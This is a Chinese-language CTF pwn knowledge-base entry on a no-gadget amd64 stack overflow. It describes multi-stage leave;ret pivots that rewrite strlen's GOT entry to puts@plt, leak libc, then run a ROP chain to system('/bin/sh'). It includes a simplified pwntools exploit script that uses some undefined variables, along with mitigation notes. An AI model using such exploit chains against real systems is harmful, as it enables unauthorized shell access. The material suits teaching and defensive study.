---
id: ctf-pwn-no-gadget-stack-pivot-strlen-got-puts-leak
title: 无 gadget 栈溢出：fgets 写 rbp-0x80 + leave_ret 多级栈迁移，把 strlen_got 改成 puts_plt 借 strlen 调用泄露 libc 再 ROP
type: scenario
domain: ctf
path: ctf/pwn
technique: stack-pivot-got-region-strlen-got-to-puts-leak
tags:
- ctf
- pwn
- stack-pivot
- leave-ret
- got-overwrite
- libc-leak
- rop
- amd64
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1088
  verified_at: '2026-12-12T21:18:26+08:00'
  notes: 已对照原文核对：fgets(s,0x1337) 后可溢出但 strlen(s)>0x80 会退出，exp 用 0x80 个 \x00 使 strlen=0 通过并覆盖 saved rbp/ret；多级 leave_ret 经 got+0x800/0x100/0x810/0x820/0x830 拨到 strlen_got+0x80 改写 strlen_got=puts_plt，借 strlen(rbp-0x80)=puts(setvbuf_got) 泄露，最后一级 ROP system('/bin/sh')，与原文 exp 注释逐段一致。
url: /docs/ctf/pwn/ctf-pwn-no-gadget-stack-pivot-strlen-got-puts-leak/
draft: false
kb_aliases:
- 无 pop rdi 栈迁移泄露 libc
- leave_ret 链改 strlen_got
- 栈迁移到 GOT 区
- fgets 写 got 绕过 gadget 缺失
---

## 一句话结论

程序只有一个 `fgets(s, 0x1337, stdin)` 栈溢出、没有 `pop rdi` 等可用 gadgets 时，可利用 fgets 始终向 `rbp-0x80` 写的特性构造多级 `leave; ret` 栈迁移：把 rbp 迁到 `strlen_got + 0x80` 后，fgets 恰好落在 `strlen_got` 上，把其改写成 `puts@plt`；随后程序内的 `strlen(rbp-0x80)` 调用变成 `puts(GOT项)` 泄露 libc，再把栈迁到程序段高地址、最后一级溢出写 ROP 链执行 `system('/bin/sh')`。

## 原理

- **弱点**：`char s[0x80]; fgets(s, 0x1337, stdin)` 无长度约束，可溢出 saved rbp/ret；但二进制内没有 `pop rdi; ret`，且 puts 只打印 rodata 常量，不能直接 pop 参数泄露。
- **fgets 的固定落点**：fgets 写入地址固定为 `rbp - 0x80`。因此只要通过上一轮溢出把 saved rbp 设为「目标地址 + 0x80」，下一轮 fgets 就能向任意（可写）地址写任意长度数据 —— 等效于一个受限的任意写。
- **多级迁移编排**：原 exp 在 GOT 附近的程序段上预先布置若干 fake 栈帧：
  - `got+0x800: [got+0x100][main]`、`got+0x810: [strlen_got+0x80][main]`、`got+0x820/0x830` 等；
  - 用 `leave; ret` 每次把一个 fake 帧作为新栈：`rbp = [rbp]`，`ret = [rbp+8]`，逐跳把 rbp 拨到 `strlen_got+0x80`；
  - 此时下一轮 fgets 落在 `strlen_got`，发送 `p64(puts_plt)` 完成 GOT 改写。
- **调用语义劫持**：程序随后执行 `strlen(s)`，动态链接经 `strlen_got` 跳转，实际调用变成 `puts`；此时 rbp 已迁到 `got+0xa0`，参数 `rbp-0x80 = got+0x20`（`setvbuf_got`），于是 puts 输出 setvbuf 的真实地址，泄露 libc。
- **收尾**：泄露后再次 `leave; ret` 迁回程序段（如 `got+0x830` 处指向 main 的帧），利用最后一轮 fgets 的栈溢出写完整 ROP：libc 内 `pop rdi; ret` + `/bin/sh` + `system`。
- 成立前提：二进制 partial RELRO（GOT 可写）、rw 段有足够空间布置 fake 帧、程序内存在一次「参数为 rbp-0x80 的 strlen 调用」可用于触发。

## 触发条件

- 栈溢出原语且落点固定在 `rbp-0x80`（fgets/gets 类）。
- 无可用的参数控制 gadget（缺 `pop rdi`），但有 GOT 可写（Partial RELRO）。
- 程序在溢出点之后会调用某个 GOT 函数（如 strlen），且其参数在栈上相对 rbp 的位置可预测。
- 能从泄露的 libc 地址确定 libc 版本/偏移。

## 利用步骤

1. 第一轮溢出：0x80 填充 + 新 rbp（`got+0x800`）+ 返回 main，使下一次 fgets 写到 `got+0x780` 起的可控区域。
2. 第二轮写入 fake 帧，把链布置成：`got+0x800→got+0x100→got+0x810→strlen_got+0x80` 的迁移路径（每帧 = 下个 rbp + leave_ret/目标函数）。
3. 当 rbp 被拨到 `strlen_got+0x80` 时，fgets 写到 `strlen_got`，发送 `p64(puts_plt)` 改写 GOT。
4. 触发 `strlen(s)`：实际执行 `puts(setvbuf_got)`，接收泄露地址并算 libc 基址。
5. 最后一次迁移把 rbp 指向布置好的 ROP 起点，溢出写 `pop_rdi_ret + /bin/sh + system`，返回或 ret 进入 ROP 链拿 shell。

## PoC

```python
from pwn import *
p64s = lambda x: p64(x)
got = 0x404000; leave_ret = 0x4012cd; main = 0x401274
puts_plt = elf.plt['puts']; strlen_got = elf.got['strlen']

# 1) 迁到 got+0x800，回 main
r.sendlineafter(b':', b'\x00'*0x80 + p64(got+0x800) + p64(main))
# 2) 布置 fake 帧，路径 got+0x100 -> got+0x810 -> strlen_got+0x80
r.sendlineafter(b'OK', b'\x00'*0x80 + p64(got+0x100) + p64(main)
                + p64(strlen_got+0x80) + p64(main) + p64(strlen_got+0x98)
                + p64(strlen) + p64(strlen_got+0x700) + p64(main))
# 3) 继续迁移到 got+0x810 / got+0x820 / got+0x830 的帧
p = p64(0) + p64(got+0x820) + p64(leave_ret) + p64(0) + p64(got+0x830) + p64(leave_ret)
p = p.ljust(0x80, b'\x00') + p64(got+0x810) + p64(leave_ret)
r.sendlineafter(b'OK', p)
# 4) 此行 fgets 落在 strlen_got 上
r.sendlineafter(b'OK', p64(puts_plt))
# 5) 接收 puts(setvbuf_got) 泄露并完成 ROP
base = u64(r.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00')) - 0x88540
rop = b'\x00'*0x88 + p64(base+0x10f75b) + p64(next(libc.search(b'/bin/sh'))) + p64(base+libc.sym['system'])
r.sendlineafter(b'OK', rop)
r.interactive()
```

（偏移与挑帧顺序按原文 exp 简化；关键是每级 rbp 最终被拨到 `strlen_got+0x80`。）

## 变体与关联

- 变体：把 strlen 换成其他「参数相对 rbp 固定」的导出函数，可泄露不同 GOT 项；若 rw 段空间不足，可把 fake 帧布置在 libc 的可写区（需先泄露）。
- 变体：没有 fgets 固定落点时，也可用 `leave; ret` + read 任意写实现同样的 GOT 改写。
- 关联：GOT 劫持基础见 [[binary-pwn-libc-got-plt-hijack-full-relro-bypass]]、[[binary-pwn-single-byte-code-patch-leave-to-push-rcx-loop]]；栈迁移见 [[binary-pwn-httpd-data-segment-overflow-extern-strlen-hijack-ret2shellcode]]。
- 边界：Full RELRO 下 GOT 不可写则失效；PIE 开启需先泄露基址；fake 帧写坏关键 GOT 会被后续调用踩到，编排顺序需避免。

## 检测与防御

- 修复：fgets 长度参数与缓冲一致；开启 Full RELRO、PIE、canary；移除无界输入。
- 检测（出题/服务侧）：多次输入长于缓冲、包含 `got` 区地址的 8 字节块；异常 GOT 写入导致函数行为改变。
